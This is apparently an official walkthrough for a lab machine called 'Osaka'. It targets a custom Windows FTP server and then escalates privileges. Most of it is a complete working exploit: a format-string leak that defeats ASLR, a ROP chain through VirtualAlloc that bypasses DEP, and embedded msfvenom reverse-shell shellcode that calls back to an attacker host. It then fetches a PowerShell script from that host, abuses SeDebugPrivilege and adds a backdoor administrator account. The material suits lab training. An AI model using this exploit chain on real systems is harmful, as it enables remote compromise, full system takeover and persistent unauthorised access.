# Osaka - Official Walkthrough

## Portscan

```
Nmap scan report for 172.16.201.152
Host is up (0.29s latency).
Not shown: 994 closed ports
PORT     STATE SERVICE
21/tcp   open  ftp
135/tcp  open  msrpc
139/tcp  open  netbios-ssn
445/tcp  open  microsoft-ds
3389/tcp open  ms-wbt-server
5357/tcp open  wsdapi
```

## FTP Enumeration

Find a custom FTP running on Port 21 (Note that it can take up to ~50s after a portscan to be reachable, since the scan itself can affect the binary):

```
Connected to 172.16.201.152.
220 Welcome to Simple FTP Server
Name (172.16.201.152:xct): xct
331 User OK, password required
Password:
230 Login successful
Remote system type is VulnOS.
ftp> ls
500 PASV is not supported
200 PORT Command successful.
150 Opening ASCII mode data connection.
 Volume in drive C has no label.
 Volume Serial Number is 80CF-7607

 Directory of C:dev

05/11/2023  01:03 PM    <DIR>          .
05/11/2023  01:03 PM    <DIR>          ..
05/11/2023  12:25 PM                29 dev.txt
05/11/2023  12:16 PM           158,208 ftp.exe
               2 File(s)        158,237 bytes
               2 Dir(s)  23,881,920,512 bytes free
226 File transfer complete.
ftp>
```

This shows the ftpserver itself & a text file inside the ftp root. Note that any login will work. We download the ftp.exe binary for local analysis.

```
ftp> binary
200 Command OK.
ftp> get ftp.exe
local: ftp.exe remote: ftp.exe
500 PASV is not supported
200 PORT Command successful.
150 Opening Binary mode data connection.
   154 KiB   44.43 KiB/s
226 File transfer complete.
158208 bytes received in 00:03 (44.43 KiB/s)
ftp>
```

## Binary Analysis

Local analysis will reveal that this server supports a "DEBUG" command which is vulnerable to a format string attack. We use it to leak the binaries base address and thus defeat ASLR.

We also notice that the "RETR" command that allows to retrieve files is vulnerable to a buffer overflow. We can not just send shellcode since DEP is enabled - the stack is not executeable. Using ROP we build a chain to give us a executeable memory for our shellcode via VirtualAlloc and then execute it.

## Full Exploit

```python
from pwn import *

# msfvenom -a x86 --platform windows -p windows/shell_reverse_tcp LHOST=10.9.1.15 LPORT=443 -f python -v sc
sc =  b""
sc += b"\xfc\xe8\x82\x00\x00\x00\x60\x89\xe5\x31\xc0\x64"
sc += b"\x8b\x50\x30\x8b\x52\x0c\x8b\x52\x14\x8b\x72\x28"
sc += b"\x0f\xb7\x4a\x26\x31\xff\xac\x3c\x61\x7c\x02\x2c"
sc += b"\x20\xc1\xcf\x0d\x01\xc7\xe2\xf2\x52\x57\x8b\x52"
sc += b"\x10\x8b\x4a\x3c\x8b\x4c\x11\x78\xe3\x48\x01\xd1"
sc += b"\x51\x8b\x59\x20\x01\xd3\x8b\x49\x18\xe3\x3a\x49"
sc += b"\x8b\x34\x8b\x01\xd6\x31\xff\xac\xc1\xcf\x0d\x01"
sc += b"\xc7\x38\xe0\x75\xf6\x03\x7d\xf8\x3b\x7d\x24\x75"
sc += b"\xe4\x58\x8b\x58\x24\x01\xd3\x66\x8b\x0c\x4b\x8b"
sc += b"\x58\x1c\x01\xd3\x8b\x04\x8b\x01\xd0\x89\x44\x24"
sc += b"\x24\x5b\x5b\x61\x59\x5a\x51\xff\xe0\x5f\x5f\x5a"
sc += b"\x8b\x12\xeb\x8d\x5d\x68\x33\x32\x00\x00\x68\x77"
sc += b"\x73\x32\x5f\x54\x68\x4c\x77\x26\x07\xff\xd5\xb8"
sc += b"\x90\x01\x00\x00\x29\xc4\x54\x50\x68\x29\x80\x6b"
sc += b"\x00\xff\xd5\x50\x50\x50\x50\x40\x50\x40\x50\x68"
sc += b"\xea\x0f\xdf\xe0\xff\xd5\x97\x6a\x05\x68\x0a\x09"
sc += b"\x01\x0f\x68\x02\x00\x01\xbb\x89\xe6\x6a\x10\x56"
sc += b"\x57\x68\x99\xa5\x74\x61\xff\xd5\x85\xc0\x74\x0c"
sc += b"\xff\x4e\x08\x75\xec\x68\xf0\xb5\xa2\x56\xff\xd5"
sc += b"\x68\x63\x6d\x64\x00\x89\xe3\x57\x57\x57\x31\xf6"
sc += b"\x6a\x12\x59\x56\xe2\xfd\x66\xc7\x44\x24\x3c\x01"
sc += b"\x01\x8d\x44\x24\x10\xc6\x00\x44\x54\x50\x56\x56"
sc += b"\x56\x46\x56\x4e\x56\x56\x53\x56\x68\x79\xcc\x3f"
sc += b"\x86\xff\xd5\x89\xe0\x4e\x56\x46\xff\x30\x68\x08"
sc += b"\x87\x1d\x60\xff\xd5\xbb\xf0\xb5\xa2\x56\x68\xa6"
sc += b"\x95\xbd\x9d\xff\xd5\x3c\x06\x7c\x0a\x80\xfb\xe0"
sc += b"\x75\x05\xbb\x47\x13\x72\x6f\x6a\x00\x53\xff\xd5"


# Login
p = remote('192.168.235.129', 21, level='debug')
p.recvuntil("220 Welcome to Simple FTP Server")
p.sendline("USER admin")
p.recvuntil("331 User OK, password required")
p.sendline("PASS admin")
p.recvuntil("230 Login successful")

# Leak Base Address for ROP
p.sendline(b"DEBUG "+b"%x|"*100)
leak = p.recvlines(numlines=2)[-1][6:]
leak = leak.split(b"|")
leak_pie = int(leak[0],16)
leak_ntdll = int(leak[4],16)

bin_base = leak_pie - 0x10f0
print(f"Binary Base:   {hex(bin_base)}")

total = 1000

rop_gadgets = [
    #[---INFO:gadgets_to_set_ebp:---]
    0xe145 + bin_base,  # POP EBP # RETN [SimpleFTP.exe] ** REBASED ** ASLR
    0xe145 + bin_base,  # skip 4 bytes [SimpleFTP.exe] ** REBASED ** ASLR
    #[---INFO:gadgets_to_set_ebx:---]
    0x1d5a9 + bin_base,  # POP EBX # RETN [SimpleFTP.exe] ** REBASED ** ASLR
    0x1,  # 0x00000001-> ebx
    #[---INFO:gadgets_to_set_edx:---]
    0x1bd7e + bin_base,  # POP EDX # RETN [SimpleFTP.exe] ** REBASED ** ASLR
    0x1000,  # 0x00001000-> edx
    #[---INFO:gadgets_to_set_ecx:---]
    0x11a2b + bin_base,  # POP ECX # RETN [SimpleFTP.exe] ** REBASED ** ASLR
    0x40,  # 0x00000040-> ecx
    #[---INFO:gadgets_to_set_edi:---]
    0x4667 + bin_base,  # POP EDI # RETN [SimpleFTP.exe] ** REBASED ** ASLR
    0x4682 + bin_base,  # RETN (ROP NOP) [SimpleFTP.exe] ** REBASED ** ASLR
    #[---INFO:gadgets_to_set_esi:---]
    0x1dff + bin_base,  # POP ESI # RETN [SimpleFTP.exe] ** REBASED ** ASLR
    0x14adb + bin_base,  # JMP [EAX] [SimpleFTP.exe]
    0x1d2bf + bin_base,  # POP EAX # RETN [SimpleFTP.exe] ** REBASED ** ASLR
    0x1e008 + bin_base,  # ptr to &VirtualAlloc() [IAT SimpleFTP.exe] ** REBASED ** ASLR
    #[---INFO:pushad:---]
    0x10d6 + bin_base,  # PUSHAD # RETN [SimpleFTP.exe] ** REBASED ** ASLR
    #[---INFO:extras:---]
    0x10da + bin_base,  # ptr to 'jmp esp' [SimpleFTP.exe] ** REBASED ** ASLR
]

rop = b""
for g in rop_gadgets:
    print(hex(g))
    rop += p32(g)

print("Press any key to send")
input()

buf = b""
buf += b"A"*(268+4)
buf += rop
buf += b"\x90"*10
buf += sc
buf += b"B"*(total-len(buf))
p.sendline(b"RETR "+buf+b"\r\n")
```

## Reverse Shell

After sending the exploit we get a shell (this was 100% reliable in testing):

```
Listening on 0.0.0.0 443
Connection received on 172.16.201.152 49680
Microsoft Windows [Version 10.0.17763.4252]
(c) 2018 Microsoft Corporation. All rights reserved.

C:\dev>whoami
osaka\wilson
```

## Privilege Enumeration

```
whoami /priv

PRIVILEGES INFORMATION
----------------------

Privilege Name                  Description                                   State
=============================== ============================================= ========
SeLoadDriverPrivilege           Load and unload device drivers                Disabled
SeDebugPrivilege                Debug programs                                Enabled
SeChangeNotifyPrivilege         Bypass traverse checking                      Enabled
SeTrustedCredManAccessPrivilege Access Credential Manager as a trusted caller Disabled
SeIncreaseWorkingSetPrivilege   Increase a process working set                Disabled
```

We notice the user has the SeDebug- and SeLoadDriverPrivilege. We can exploit both of them, here I will show the Debug variant.

## Privilege Escalation (SeDebugPrivilege)

```
wget https://raw.githubusercontent.com/decoder-it/psgetsystem/master/psgetsys.ps1
iwr http://10.9.1.15:8000/psgetsys.ps1 -o psgetsys.ps1

import-module .\psgetsys.ps1
Get-Process winlogon # note the pid and use it below
[MyProcess]::CreateProcessFromParent("544","c:\windows\system32\cmd.exe", "/c net user offsec Start123! /add")
[MyProcess]::CreateProcessFromParent("544","c:\windows\system32\cmd.exe", "/c net localgroup administrators offsec /add")
```

This adds a new administrator user with which we connect via RDP to read the proof flag.
